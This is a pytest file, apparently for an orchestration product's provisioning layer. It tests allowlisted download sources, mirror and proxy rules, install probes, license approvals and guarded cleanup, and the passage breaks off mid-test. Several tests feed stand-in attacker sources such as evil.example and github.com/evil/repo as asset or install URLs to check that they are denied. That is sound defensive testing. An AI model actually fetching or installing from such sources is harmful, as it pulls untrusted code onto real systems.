"""D 批重跑 Phase 3 按需准备（A1–A5）离线回归：全替身，无网络/无容器/无 skip。"""
from __future__ import annotations

import hashlib
import json
from pathlib import Path

import pytest

from orchestrator.product import contract_form as CF
from orchestrator.product import live_cards as LC
from orchestrator.product import live_service as LS
from orchestrator.product import provisioning as PR
from orchestrator.product import report_render as RR
from orchestrator.product.config import ProductConfig
from orchestrator.product.errors import ProductError
from orchestrator.product.gate1 import binding_digest
from orchestrator.product.task_store import TaskStore
from tests.product import test_core_d_revision_attempt as RV

GIB = PR.GIB


def _profile(tmp_path: Path):
    tmp_path.mkdir(parents=True, exist_ok=True)
    src = tmp_path / "cache_src"
    src.mkdir(parents=True, exist_ok=True)
    body = b"cache-file-bytes"
    (src / "m.bin").write_bytes(body)
    manifest = tmp_path / "manifest.json"
    manifest.write_text(json.dumps({
        "schema": "simpraxis.product.platform_cache_manifest.v1",
        "files": [{"relpath": "m.bin", "bytes": len(body),
                   "sha256": hashlib.sha256(body).hexdigest()}],
        "generated_utc": "2026-12-24T00:00:00Z"}), encoding="utf-8")
    prof = tmp_path / "profile.json"
    prof.write_text(json.dumps({
        "schema": "simpraxis.product.platform_profile.v1",
        "profile_id": "fixture_p3", "image": "synthetic:1",
        "readonly_mounts": [{"source": str(src), "target": "/opt/cache",
                             "manifest": str(manifest)}],
        "writable_mounts": [{"key": "home", "target": "/home/runner"}]}),
        encoding="utf-8")
    return prof


def _cfg(tmp_path: Path, *, provisioning=None, profile=None,
         assets=None, max_install_seconds=None):
    import copy
    cfg = RV._cfg(tmp_path)
    cfg.extra["platforms"] = copy.deepcopy(cfg.extra["platforms"])
    if provisioning is not None:
        cfg.provisioning = dict(provisioning)
    if profile is not None:
        cfg.extra["platforms"]["mujoco"]["platform_profile"] = str(profile)
    if assets is not None:
        cfg.extra["platforms"]["mujoco"]["provisioning_assets"] = assets
    if max_install_seconds is not None:
        cfg.provisioning["max_install_seconds"] = max_install_seconds
    cfg.validate()
    return cfg


def _task(cfg, *, toolchain="mujoco"):
    return {"task_id": "pt-0123456789ab", "version": 1,
            "statement": "用 mujoco 验证准备",
            "track": 1, "question_no": 1, "toolchain": toolchain,
            "budget": cfg.budget_dict,
            "environment": {"mode": "production", "run_mode": "production",
                "acceptance_clauses": ["验收条款一：可复算的事实可测",
                                       "验收条款二：真实证据非自报",
                                       "验收条款三：可独立复跑"]}}


def test_a1_image_reuse_no_download_and_digest_mismatch_blocks(tmp_path):
    env = PR.ProvisioningEnvelope(tmp_path / "root", allowed_sources=["hf-mirror"])
    digest = "sha256:" + "d09e0503" + "0" * 56
    pulls: list[str] = []
    inspected: list[str] = []

    def inspect_ok(img):
        inspected.append(img)
        return {"present": True, "digest": digest}

    out = PR.ensure_image_ready(
        env, "simpraxis/gazebo:d-harmonic", expected_digest=digest,
        inspect_fn=inspect_ok, pull_fn=lambda *a: pulls.append("pull"))
    assert out["status"] == "reused" and out["downloaded"] is False
    assert out["receipt"]["status"] == "reused"
    assert inspected == ["simpraxis/gazebo:d-harmonic"]
    assert pulls == []  # 已存在且摘要匹配 → 不重复下载
    audit = [json.loads(x) for x in env.audit_log.read_text().splitlines()]
    assert audit[-1]["action"] == "image_ensure"
    assert audit[-1]["status"] == "reused"
    # 摘要不符 → 阻塞，不下载
    with pytest.raises(ProductError) as ei:
        PR.ensure_image_ready(
            env, "simpraxis/gazebo:d-harmonic", expected_digest="sha256:" + "f" * 64,
            inspect_fn=inspect_ok, pull_fn=lambda *a: pulls.append("pull"))
    assert ei.value.code == "PROVISIONING_IMAGE_DIGEST_MISMATCH"
    assert pulls == []
    # 缺件且无授权计划 → 阻塞
    with pytest.raises(ProductError) as ei2:
        PR.ensure_image_ready(
            env, "simpraxis/new:1", inspect_fn=lambda _i: None,
            pull_fn=lambda *a: pulls.append("pull"))
    assert ei2.value.code == "PROVISIONING_IMAGE_MISSING"
    assert pulls == []
    # 缺件且有包络内计划 + 替身拉取 → 下载一次并复核摘要
    item = {"name": "img.tar", "url": "https://hf-mirror.com/img.tar",
            "bytes": 1000, "license": "apache-2.0",
            "sha256": "e" * 64}
    state = {"present": False}

    def pull_stub(img, it):
        state["present"] = True
        pulls.append("pull")
        return {"digest": "sha256:" + "e" * 64}

    out2 = PR.ensure_image_ready(
        env, "simpraxis/new:1", inspect_fn=lambda _i: None,
        pull_fn=pull_stub, plan_item=item, free_bytes=50 * GIB)
    assert out2["status"] == "downloaded" and pulls == ["pull"]
    assert out2["receipt"]["items"][0]["license"] == "apache-2.0"
    # 磁盘低于 min_free_bytes → 停止新获取（不调 pull）
    pulls2: list[str] = []
    with pytest.raises(ProductError) as ei3:
        PR.ensure_image_ready(
            env, "simpraxis/new2:1", inspect_fn=lambda _i: None,
            pull_fn=lambda *a: pulls2.append("pull"), plan_item=item,
            free_bytes=env.min_free_bytes - 1)
    assert ei3.value.code == "PROVISIONING_DISK_FLOOR"
    assert pulls2 == []


def test_a1_live_service_preflight_before_design_and_blocks_on_failure(
        tmp_path, monkeypatch):
    prof = _profile(tmp_path)
    cfg = _cfg(tmp_path, provisioning={"allowed_sources": ["hf-mirror"]},
               profile=prof)
    store = TaskStore(cfg.root)
    tid, contract = RV._approved_task(store, cfg, "A1 设计前预置")
    order: list[str] = []
    import orchestrator.product.provisioning as PRmod
    real_platform = PRmod.ensure_platform_ready

    def wrapped_platform(*a, **kw):
        order.append("ensure_platform_ready")
        return real_platform(*a, **kw)

    def wrapped_image(*a, **kw):
        order.append("ensure_image_ready")
        return {"status": "reused", "downloaded": False,
                "image": "synthetic:1", "digest": "sha256:" + "a" * 64,
                "receipt": {"schema": PR.RECEIPT_SCHEMA, "status": "reused"}}

    monkeypatch.setattr(PRmod, "ensure_platform_ready", wrapped_platform)
    monkeypatch.setattr(PRmod, "ensure_image_ready", wrapped_image)
    monkeypatch.setattr(LS.LiveProductionService, "_kb_lookup",
                        lambda self, tid_, task_, *, query, phase: {
                            "query": query, "phase": phase, "status": {},
                            "hits": [], "log": ""})
    monkeypatch.setattr(LS.LiveProductionService, "_stage_kb_assets",
                        lambda self, tid_, hits, d: [])

    def fake_session(self, tid_, st_, *, phase, **kw):
        order.append("design_session" if phase == "design" else phase)
        return {"ok": False, "error": "stop-after-preflight", "rc": 1,
                "timed_out": False, "elapsed_s": 0.1, "watchdog": {},
                "proxy_stats": {}, "cleanup": {}, "transcript": ""}

    monkeypatch.setattr(LS.LiveProductionService, "_run_session", fake_session)
    svc = LS.LiveProductionService(cfg, contract=contract)
    svc.notify_result = lambda task_id, **kw: {"status": "skipped"}
    out = svc.run(tid)
    assert out["status"] == "blocked" or out.get("code") == "DESIGN_SESSION_FAILED"
    assert order == ["ensure_platform_ready", "ensure_image_ready",
                     "design_session"], order
    evp = store.task_path(tid, "evidence", "provisioning_receipt.json")
    assert evp.is_file()
    rec = json.loads(evp.read_text(encoding="utf-8"))
    assert rec["platform"]["status"] == "ready"
    assert rec["image"]["status"] == "reused"
    st = json.loads(store.task_path(
        tid, "state", "live_service_state.json").read_text(encoding="utf-8"))
    assert "provisioning_receipt" in st
    assert any(e["kind"] == "provisioning_preflight_ok"
               for e in store.events(tid))

    # 预置/探针失败 → 阻塞，不启动设计会话
    tid2, contract2 = RV._approved_task(store, cfg, "A1 预置失败阻塞")

    def fail_platform(*a, **kw):
        raise ProductError("PROVISIONING_PROBE_FAILED", "probe failed")

    monkeypatch.setattr(PRmod, "ensure_platform_ready", fail_platform)
    called: list[str] = []

    def fake_session2(self, tid_, st_, *, phase, **kw):
        called.append(phase)
        return {"ok": True, "rc": 0, "timed_out": False, "elapsed_s": 0.1,
                "watchdog": {}, "proxy_stats": {}, "cleanup": {},
                "transcript": "x"}

    monkeypatch.setattr(LS.LiveProductionService, "_run_session", fake_session2)
    svc2 = LS.LiveProductionService(cfg, contract=contract2)
    svc2.notify_result = lambda task_id, **kw: {"status": "skipped"}
    out2 = svc2.run(tid2)
    assert out2.get("code") == "PROVISIONING_PROBE_FAILED", out2
    assert called == []
    assert store.get_task(tid2)["state"] == "delivered"
    assert store.get_task(tid2)["result_status"] == "external_blocked"
    assert store.read_result(tid2)["error_code"] == "PROVISIONING_PROBE_FAILED"


def test_a2_gate1_envelope_card_binding_and_out_of_envelope(tmp_path):
    assets = [
        {"name": "asset1", "url": "https://hf-mirror.com/models/a.bin",
         "bytes": 1234, "license": "apache-2.0", "sha256": "a" * 64,
         "version": "1.0"},
        {"name": "repo1", "url": "https://github.com/allowed-org/repo/tarball",
         "bytes": 200, "license": "mit", "sha256": "c" * 64,
         "version": "v2.0-commit-abc1234"},
    ]
    cfg = _cfg(tmp_path, provisioning={
        "allowed_sources": ["hf-mirror", "https://github.com/allowed-org"],
        "max_install_seconds": 1200}, assets=assets)
    task = _task(cfg)
    res = CF.build_contract(task, cfg)
    assert res["status"] == "ok", res
    contract = res["contract"]
    env = contract["environment"]
    penv = env["provisioning_envelope"]
    assert penv["allowed_sources"] == [
        {"host": "hf-mirror.com", "path_prefix": ""},
        {"host": "github.com", "path_prefix": "/allowed-org"}]
    assert penv["estimated_download_bytes"] == 1434
    assert penv["disk_budget"]["min_free_bytes"] == 20 * GIB
    assert penv["install_root"].endswith("/downloads")
    assert penv["max_install_seconds"] == 1200
    assert penv["assets"][0]["sha256"] == "a" * 64
    assert penv["assets"][1]["version"] == "v2.0-commit-abc1234"
    assert penv["restricted_licenses_require_user_approval"] is True
    # Gate1 卡列出完整信封字段
    card = LC.build_gate1_card(
        task=task, bound_digest="b" * 64,
        checklist=contract["checklist"], contract=contract, cfg=cfg,
        expires_at_ms=10 ** 15, callback_prefix="gate1-x")
    text = json.dumps(card, ensure_ascii=False)
    assert "预置授权信封" in text
    assert "hf-mirror.com" in text and "github.com/allowed-org" in text
    assert "1234" in text and "1434 B" in text
    assert "安装位置" in text and "最长耗时" in text and "1200" in text
    assert "a" * 64 in text and "v2.0-commit-abc1234" in text
    assert "apache-2.0" in text and "mit" in text
    # 信封进入 Gate1 绑定摘要：改动信封 → binding digest 改变
    cfg2 = _cfg(tmp_path / "c2", provisioning={
        "allowed_sources": ["hf-mirror", "https://github.com/allowed-org"],
        "max_install_seconds": 1201}, assets=assets)
    contract2 = CF.build_contract(_task(cfg2), cfg2)["contract"]
    assert contract2["environment"]["provisioning_envelope"] != penv
    d1 = binding_digest(
        task_id=task["task_id"], statement=task["statement"], track=task["track"],
        question_no=task["question_no"], toolchain=task["toolchain"],
        bank_sha256="", checklist=contract["checklist"],
        budget=cfg.budget_dict, environment=env,
        external_contact_scope=contract["external_contact_scope"],
        media_scope=contract["media_scope"], version=1)
    d2 = binding_digest(
        task_id=task["task_id"], statement=task["statement"], track=task["track"],
        question_no=task["question_no"], toolchain=task["toolchain"],
        bank_sha256="", checklist=contract2["checklist"],
        budget=cfg2.budget_dict, environment=contract2["environment"],
        external_contact_scope=contract2["external_contact_scope"],
        media_scope=contract2["media_scope"], version=1)
    assert d1 != d2
    # 信封外 URL 拒绝（合同构建阻塞，不产出 Gate1）
    bad_cfg = _cfg(tmp_path / "c3", provisioning={"allowed_sources": ["hf-mirror"]},
                   assets=[{"name": "evil", "url": "https://evil.example/x",
                            "bytes": 1, "license": "mit", "version": "1"}])
    bad = CF.build_contract(_task(bad_cfg), bad_cfg)
    assert bad["status"] == "needs_clarification"
    assert any("PROVISIONING_SOURCE_DENIED" in x for x in bad["clarifications"])
    # 动态探测/非白名单主机不得混入卡内：平台静态字段之外的 probe 输出被忽略
    cfg4 = _cfg(tmp_path / "c4", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg4.extra["platforms"]["mujoco"]["probe_output"] = {
        "host": "evil-dynamic.example", "digest": "probe-only"}
    c4 = CF.build_contract(_task(cfg4), cfg4)["contract"]
    card4 = LC.build_gate1_card(
        task=_task(cfg4), bound_digest="b" * 64,
        checklist=c4["checklist"], contract=c4, cfg=cfg4,
        expires_at_ms=10 ** 15, callback_prefix="gate1-y")
    assert "evil-dynamic.example" not in json.dumps(card4, ensure_ascii=False)
    assert "probe-only" not in json.dumps(card4, ensure_ascii=False)


def test_a3_mirrors_build_direct_install_probe(tmp_path):
    env = PR.ProvisioningEnvelope(tmp_path / "root", allowed_sources=["hf-mirror"])
    for okm in ("https://pypi.tuna.tsinghua.edu.cn/simple",
                "mirrors.ustc.edu.cn", "pypi.mirrors.ustc.edu.cn"):
        assert env.check_package_mirror(okm) in PR.PACKAGE_MIRROR_HOSTS
    for badm in ("mirrors.aliyun.com", "https://evil.example/simple",
                 "http://pypi.tuna.tsinghua.edu.cn/simple"):
        with pytest.raises(ProductError) as eim:
            env.check_package_mirror(badm)
        assert eim.value.code == "PROVISIONING_MIRROR_DENIED"
    bad_cfg = ProductConfig(root=tmp_path / "badcfg", provisioning={
        "allowed_mirror_hosts": ["mirrors.aliyun.com"]})
    with pytest.raises(ProductError) as eic:
        bad_cfg.validate()
    assert eic.value.code == "PROVISIONING_MIRROR_DENIED"
    ok_cfg = ProductConfig(root=tmp_path / "okcfg", provisioning={
        "allowed_mirror_hosts": ["mirrors.ustc.edu.cn"]})
    ok_cfg.validate()
    # 容器构建直连、剥离代理
    with pytest.raises(ProductError) as eib:
        PR.ProvisioningEnvelope.guard_build_argv(
            ["docker", "build", "--build-arg", "http_proxy=http://host:1"])
    assert eib.value.code == "PROVISIONING_BUILD_PROXY_FORBIDDEN"
    benv = PR.ProvisioningEnvelope.direct_build_env({
        "http_proxy": "http://p", "HTTPS_PROXY": "http://p",
        "PATH": "/usr/bin", "SIMPRAXIS_USE_PROXY": "1"})
    assert "http_proxy" not in benv and "HTTPS_PROXY" not in benv
    assert benv["SIMPRAXIS_USE_PROXY"] == "0" and benv["PATH"] == "/usr/bin"
    # 安装后真实导入 + 最小步进探针（传感器无头 EGL）；记录来源/版本/摘要/许可
    recipe = {
        "assets": [{"name": "pkg", "source": "https://hf-mirror.com/pkg.tar.gz",
                    "version": "1.2.3", "sha256": "b" * 64, "license": "mit",
                    "bytes": 100}],
        "imports": ["numpy"],
        "mirrors": ["https://pypi.tuna.tsinghua.edu.cn/simple"],
        "env": {"http_proxy": "http://host-proxy:1", "PATH": "/usr/bin"},
        "minimal_step": {"steps": 5, "sensor": True, "headless_egl": True},
    }
    seen = {}

    def install_fn(info):
        seen["install_env"] = info["env"]
        seen["assets"] = info["assets"]
        return {"installed": True, "receipt": "inst-1"}

    def probe_ok(info):
        return {"import_ok": True, "minimal_step_ok": True, "steps_run": 5,
                "egl_headless": True, "sensor_probe_ok": True,
                "renderer": "EGL"}

    out = PR.run_install_and_probe(
        env, recipe, install_fn=install_fn, probe_fn=probe_ok,
        free_bytes=50 * GIB)
    assert out["status"] == "installed_and_probed"
    assert seen["install_env"]["SIMPRAXIS_USE_PROXY"] == "0"
    assert "http_proxy" not in seen["install_env"]
    assert out["assets"][0]["source"] == "https://hf-mirror.com/pkg.tar.gz"
    assert out["assets"][0]["version"] == "1.2.3"
    assert out["assets"][0]["sha256"] == "b" * 64
    assert out["assets"][0]["license"] == "mit"
    audit = [json.loads(x) for x in env.audit_log.read_text().splitlines()]
    assert audit[-1]["action"] == "install_probe" and audit[-1]["status"] == "ok"
    assert audit[-1]["assets"][0]["version"] == "1.2.3"
    # 仅 import 成功 / 缺最小步进 / 传感器非无头 EGL → 探针失败阻塞
    for bad_probe in (
            {"import_ok": True},
            {"import_ok": True, "minimal_step_ok": False, "steps_run": 0,
             "egl_headless": True, "sensor_probe_ok": True},
            {"import_ok": True, "minimal_step_ok": True, "steps_run": 5,
             "egl_headless": False, "sensor_probe_ok": True}):
        called = []
        with pytest.raises(ProductError) as eip:
            PR.run_install_and_probe(
                env, recipe, install_fn=lambda _i: called.append("install"),
                probe_fn=lambda _i, bp=bad_probe: bp, free_bytes=50 * GIB)
        assert eip.value.code == "PROVISIONING_PROBE_FAILED"
    # 探针抛错 / 安装抛错 → 阻塞且写失败审计
    def probe_boom(_i):
        raise RuntimeError("egl fail")

    with pytest.raises(RuntimeError):
        PR.run_install_and_probe(env, recipe, install_fn=install_fn,
                                 probe_fn=probe_boom, free_bytes=50 * GIB)
    audit2 = [json.loads(x) for x in env.audit_log.read_text().splitlines()]
    assert audit2[-1]["status"] == "failed"
    # 信封外来源拒绝（安装前）
    called2 = []
    bad_recipe = dict(recipe, assets=[dict(recipe["assets"][0],
                                           source="https://evil.example/pkg")])
    with pytest.raises(ProductError) as eis:
        PR.run_install_and_probe(env, bad_recipe,
                                 install_fn=lambda _i: called2.append(1),
                                 probe_fn=probe_ok, free_bytes=50 * GIB)
    assert eis.value.code == "PROVISIONING_SOURCE_DENIED" and called2 == []
    # 受限许可无用户批准 fail-closed；显式逐次批准记录才允许
    restricted = dict(recipe, assets=[dict(recipe["assets"][0],
                                           license="llama-3-community")])
    with pytest.raises(ProductError) as eil:
        PR.run_install_and_probe(env, restricted,
                                 install_fn=lambda _i: None,
                                 probe_fn=probe_ok, free_bytes=50 * GIB)
    assert eil.value.code == "PROVISIONING_LICENSE_RESTRICTED"
    approval = {"pkg": {"approved": True, "approver_id": "human:owner",
                        "approval_ref": "appr-1",
                        "license": "llama-3-community"}}
    out_r = PR.run_install_and_probe(
        env, restricted, install_fn=install_fn, probe_fn=probe_ok,
        free_bytes=50 * GIB, user_license_approvals=approval)
    assert out_r["assets"][0]["license_approved_by_user"] is True
    # 探针失败经 live_service 预置门阻塞：直接调用 _provisioning_preflight
    prof = _profile(tmp_path / "p3")
    cfg = _cfg(tmp_path / "live", provisioning={"allowed_sources": ["hf-mirror"]},
               profile=prof)
    cfg.extra["platforms"]["mujoco"]["install_probe"] = recipe
    store = TaskStore(cfg.root)
    tid, contract = RV._approved_task(store, cfg, "A3 探针失败阻塞")
    ip_env = contract["environment"]["provisioning_envelope"]["install_probe"]
    assert ip_env["assets"][0]["source"] == recipe["assets"][0]["source"]
    assert ip_env["assets"][0]["sha256"] == "b" * 64
    assert ip_env["minimal_step"]["sensor"] is True
    svc = LS.LiveProductionService(
        cfg, contract=contract,
        provisioning_hooks={
            "install_fn": install_fn,
            "probe_fn": lambda _i: {"import_ok": True},
            "inspect_fn": lambda _img: {"present": True,
                                        "digest": "sha256:" + "c" * 64}})
    lease = store.acquire_execution_slot(tid, "probe-owner", 60)
    assert lease is not None
    st = svc._load_state(tid)
    with pytest.raises(ProductError) as eip2:
        svc._provisioning_preflight(tid, store.get_task(tid), st,
                                    "probe-owner",
                                    int(lease["lease_generation"]))
    assert eip2.value.code == "PROVISIONING_PROBE_FAILED"


def test_a4_cleanup_case_guard_protected_roots_and_disk_floor(tmp_path):
    root = tmp_path / "root"
    cache = root / "cache"
    sub = cache / "job1"
    sub.mkdir(parents=True)
    (sub / "a.tmp").write_bytes(b"123")
    env = PR.ProvisioningEnvelope(root)
    # case 式根前缀守卫：cache2 不是 cache 的子路径（前缀边界）→ 拒绝
    cache2 = root / "cache2"
    cache2.mkdir()
    (cache2 / "x.tmp").write_bytes(b"1")
    with pytest.raises(ProductError) as eic:
        env.cleanup_task_paths([str(cache2 / "x.tmp")], apply=True)
    assert eic.value.code == "PROVISIONING_PATH_FORBIDDEN"
    assert (cache2 / "x.tmp").is_file()
    # 受保护根（$D 证据根/私库/KB/他方）不得作为 task-owned 根
    for forbidden in (
            "/mnt/artifacts/simpraxis/core/d",
            "/mnt/artifacts/embodied-kb/data",
            "/home/vipuser/embodied-ai-sim-knowledge-base",
            "/mnt/artifacts/stage2"):
        with pytest.raises(ProductError) as eif:
            PR.ProvisioningEnvelope(root, task_owned_roots=[forbidden])
        assert eif.value.code == "PROVISIONING_PATH_FORBIDDEN", forbidden
    # ls-before-rm 审计与正常清理
    plan = env.cleanup_task_paths([str(sub)], apply=False)
    assert plan["applied"] is False and sub.exists()
    audit = [json.loads(x) for x in env.audit_log.read_text().splitlines()]
    assert audit[-1]["action"] == "cleanup_plan"
    env.cleanup_task_paths([str(sub)], apply=True)
    assert not sub.exists()
    # 磁盘低于 min_free_bytes 停止新获取（fetcher 不被调用）
    called: list[int] = []
    item = {"name": "w.bin", "url": "https://hf-mirror.com/w.bin",
            "bytes": 10, "license": "apache-2.0"}
    with pytest.raises(ProductError) as eid:
        env.apply_download_batch([item], lambda _it, _d: called.append(1),
                                 free_bytes=env.min_free_bytes - 1)
    assert eid.value.code == "PROVISIONING_DISK_FLOOR" and called == []
    with pytest.raises(ProductError) as eid2:
        env.check_disk_floor(env.min_free_bytes - 1)
    assert eid2.value.code == "PROVISIONING_DISK_FLOOR"
    # 配置 max_install_seconds 非法拒绝
    with pytest.raises(ProductError) as eim:
        ProductConfig(root=tmp_path / "c", provisioning={
            "max_install_seconds": 0}).validate()
    assert eim.value.code == "PROVISIONING_CONFIG_INVALID"


def test_a5_stack_selection_boundaries_ledger_and_design_artifact(tmp_path):
    env = PR.ProvisioningEnvelope(
        tmp_path / "root",
        allowed_sources=["hf-mirror", "https://github.com/allowed-org"])
    sel = {"name": "open-stack-a",
           "source": "https://github.com/allowed-org/repo",
           "commit": "a" * 40, "version": "v1.2.3",
           "license": "apache-2.0", "reason": "最贴合题面的开源仿真栈"}
    rec = PR.validate_stack_selection(env, sel)
    assert rec["schema"] == "simpraxis.product.stack_selection.v1"
    assert rec["host"] == "github.com" and rec["license"] == "apache-2.0"
    assert rec["commit"] == "a" * 40 and rec["license_approved_by_user"] is False
    audit = [json.loads(x) for x in env.audit_log.read_text().splitlines()]
    assert audit[-1]["action"] == "stack_selection"
    assert audit[-1]["commit"] == "a" * 40
    assert audit[-1]["source"] == "https://github.com/allowed-org/repo"
    assert audit[-1]["version"] == "v1.2.3"
    assert audit[-1]["license"] == "apache-2.0"
    # 信封外仓库拒绝
    with pytest.raises(ProductError) as eis:
        PR.validate_stack_selection(env, dict(
            sel, source="https://github.com/evil/repo"))
    assert eis.value.code == "PROVISIONING_SOURCE_DENIED"
    # 路径前缀白名单外拒绝
    with pytest.raises(ProductError) as eip:
        PR.validate_stack_selection(env, dict(
            sel, source="https://github.com/other-org/repo"))
    assert eip.value.code == "PROVISIONING_SOURCE_DENIED"
    # 受限/未知许可无批准 fail-closed；显式用户逐次批准才允许
    rsel = dict(sel, license="llama-3-community")
    with pytest.raises(ProductError) as eil:
        PR.validate_stack_selection(env, rsel)
    assert eil.value.code == "PROVISIONING_LICENSE_RESTRICTED"
    approval = {"open-stack-a": {
        "approved": True, "approver_id": "human:owner",
        "approval_ref": "appr-a", "license": "llama-3-community"}}
    rec_r = PR.validate_stack_selection(env, rsel,
                                        user_license_approvals=approval)
    assert rec_r["license_approved_by_user"] is True
    # 设计产物集成：stack_selection.json 经校验写入 evidence/state/事件/报告
    cfg = RV._cfg(tmp_path / "live")
    cfg.provisioning = {"allowed_sources": ["hf-mirror",
                                            "https://github.com/allowed-org"]}
    cfg.extra["platforms"] = {
        "mujoco": {**cfg.extra["platforms"]["mujoco"],
                   "stack_probe": {"steps": 3, "sensor": True,
                                   "headless_egl": True}}}
    store = TaskStore(cfg.root)
    tid, contract = RV._approved_task(store, cfg, "A5 设计产物选择")
    calls = {"install": 0, "probe": 0}

    def stack_install(info):
        calls["install"] += 1
        assert info["selection"]["commit"] == "a" * 40
        assert info["env"]["SIMPRAXIS_USE_PROXY"] == "0"
        return {"installed": "stack-a", "commit": info["selection"]["commit"]}

    def stack_probe(info):
        calls["probe"] += 1
        return {"import_ok": True, "minimal_step_ok": True, "steps_run": 3,
                "egl_headless": True, "sensor_probe_ok": True}

    svc = LS.LiveProductionService(
        cfg, contract=contract, owner="sel-owner",
        provisioning_hooks={"install_fn": stack_install,
                            "probe_fn": stack_probe})
    lease = store.acquire_execution_slot(tid, "sel-owner", 60)
    gen = int(lease["lease_generation"])
    st = svc._load_state(tid)
    dout = tmp_path / "dout"
    dout.mkdir()
    (dout / "stack_selection.json").write_text(
        json.dumps(sel, ensure_ascii=False), encoding="utf-8")
    rec2 = svc._validate_design_stack_selection(tid, dout, st, "sel-owner", gen)
    assert rec2["name"] == "open-stack-a"
    assert calls == {"install": 1, "probe": 1}
    evp = store.task_path(tid, "evidence", "stack_selection.json")
    assert evp.is_file() and json.loads(evp.read_text())["commit"] == "a" * 40
    rcp = store.task_path(tid, "evidence", "stack_install_receipt.json")
    assert rcp.is_file()
    rcpt = json.loads(rcp.read_text())
    assert rcpt["status"] == "stack_installed_and_probed"
    assert rcpt["selection"]["commit"] == "a" * 40
    assert st["stack_selection"]["license"] == "apache-2.0"
    assert st["stack_install_receipt"]["install"]["installed"] == "stack-a"
    assert any(e["kind"] == "stack_selection_recorded"
               for e in store.events(tid))
    assert any(e["kind"] == "stack_install_probed"
               for e in store.events(tid))
    solve_in = svc._stack_solve_inputs(st)
    assert "STACK_SELECTION.json" in solve_in
    sin = json.loads(solve_in["STACK_SELECTION.json"])
    assert sin["selection"]["commit"] == "a" * 40
    assert sin["install_receipt"]["probe"]["egl_headless"] is True
    # 报告渲染包含选择来源/提交/版本/许可
    doc = {"schema": "simpraxis.product.live_result.v1", "task_id": tid,
           "status": "accepted", "answer": "a", "media": [],
           "candidates": [], "qualification": "q",
           "stack_selection": rec2}
    rp = store.task_path(tid, "result", "report.html")
    RR.write_report(doc, task_dir=store.task_dir(tid), out_path=rp)
    html = rp.read_text(encoding="utf-8")
    assert "开源被测栈选择" in html and "open-stack-a" in html
    assert "a" * 40 in html and "v1.2.3" in html and "apache-2.0" in html
    store.release_execution(tid, "sel-owner", gen, requeue=False)
    # 设计产物选了信封外仓库 → 拒绝（不写证据）
    tid2, contract2 = RV._approved_task(store, cfg, "A5 信封外拒绝")
    outside_calls = {"install": 0, "probe": 0}
    svc2 = LS.LiveProductionService(
        cfg, contract=contract2, owner="sel2",
        provisioning_hooks={
            "install_fn": lambda info: outside_calls.__setitem__(
                "install", outside_calls["install"] + 1) or {"ok": True},
            "probe_fn": lambda info: {"import_ok": True,
                                      "minimal_step_ok": True,
                                      "steps_run": 3,
                                      "egl_headless": True,
                                      "sensor_probe_ok": True}})
    lease2 = store.acquire_execution_slot(tid2, "sel2", 60)
    dout2 = tmp_path / "dout2"
    dout2.mkdir()
    (dout2 / "stack_selection.json").write_text(json.dumps(
        dict(sel, source="https://github.com/evil/repo")), encoding="utf-8")
    st2 = svc2._load_state(tid2)
    with pytest.raises(ProductError) as eio:
        svc2._validate_design_stack_selection(
            tid2, dout2, st2, "sel2", int(lease2["lease_generation"]))
    assert eio.value.code == "PROVISIONING_SOURCE_DENIED"
    assert outside_calls == {"install": 0, "probe": 0}
    assert not store.task_path(tid2, "evidence", "stack_selection.json").is_file()
    # 无适配器 → 明确 PROVISIONING_ADAPTER_MISSING，不落证据
    store.release_execution(tid2, "sel2", int(lease2["lease_generation"]),
                            requeue=False)
    dout3 = tmp_path / "dout3"
    dout3.mkdir()
    (dout3 / "stack_selection.json").write_text(json.dumps(sel),
                                                encoding="utf-8")
    tid3, contract3 = RV._approved_task(store, cfg, "A5 无适配器")
    svc3 = LS.LiveProductionService(cfg, contract=contract3, owner="sel3",
                                    provisioning_hooks={})
    lease3 = store.acquire_execution_slot(tid3, "sel3", 60)
    st3 = svc3._load_state(tid3)
    with pytest.raises(ProductError) as eia:
        svc3._validate_design_stack_selection(
            tid3, dout3, st3, "sel3", int(lease3["lease_generation"]))
    assert eia.value.code == "PROVISIONING_ADAPTER_MISSING"
    assert not store.task_path(tid3, "evidence",
                               "stack_install_receipt.json").is_file()


def test_h1_end_to_end_contract_verify_preflight_uses_approved_envelope(
        tmp_path):
    prof_free = None
    base = _cfg(tmp_path / "e2e", provisioning={
        "allowed_sources": ["hf-mirror"]},
        assets=[{"name": "a.bin", "url": "https://hf-mirror.com/models/a.bin",
                 "bytes": 123, "license": "apache-2.0", "sha256": "1" * 64,
                 "version": "1.0"}])
    cfg = _cfg(tmp_path / "e2e", provisioning={"allowed_sources": ["hf-mirror"]})
    asset_data = b"a" * 123
    asset_sha = hashlib.sha256(asset_data).hexdigest()
    cfg.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64,
        "provisioning_assets": [
            {"name": "a.bin", "url": "https://hf-mirror.com/models/a.bin",
             "bytes": 123, "license": "apache-2.0", "sha256": asset_sha,
             "version": "1.0"}],
        "install_probe": {
            "assets": [{"name": "pkg", "source": "https://hf-mirror.com/pkg",
                        "version": "2.0", "sha256": "2" * 64,
                        "license": "mit", "bytes": 64}],
            "imports": ["mujoco"],
            "minimal_step": {"steps": 4, "sensor": True,
                             "headless_egl": True}},
        "license_approvals": {"pkg": {"approved": True,
                                      "approver_id": "human:owner",
                                      "approval_ref": "appr-pkg",
                                      "license": "mit"}},
    })
    cleanup_dir = cfg.root / "cache" / "job-e2e"
    cleanup_dir.mkdir(parents=True)
    (cleanup_dir / "x.tmp").write_bytes(b"1")
    cfg.extra["platforms"]["mujoco"]["cleanup_paths"] = [str(cleanup_dir)]
    store = TaskStore(cfg.root)
    tid, _ = RV._approved_task(store, cfg, "H1 端到端预置")
    # CF.build_contract → verify_task_contract → 运行时从绑定 contract 快照派生
    verified = CF.verify_task_contract(store, cfg, tid)
    envp = verified["environment"]["provisioning_envelope"]
    assert envp["image"] == "fixture/p3:1"
    assert envp["image_digest"] == "sha256:" + "d" * 64
    assert envp["download_plan"][0]["dest_rel"] == "a.bin"
    assert envp["install_probe"]["minimal_step"]["sensor"] is True
    assert envp["license_approvals"]["pkg"]["approval_ref"] == "appr-pkg"
    assert envp["cleanup_paths"] == [str(cleanup_dir)]
    order: list[str] = []

    def inspect_ok(img):
        order.append("inspect")
        assert img == "fixture/p3:1"
        return {"present": True, "digest": "sha256:" + "d" * 64}

    def install_fn(info):
        order.append("install")
        return {"installed": True}

    def probe_fn(info):
        order.append("probe")
        return {"import_ok": True, "minimal_step_ok": True, "steps_run": 4,
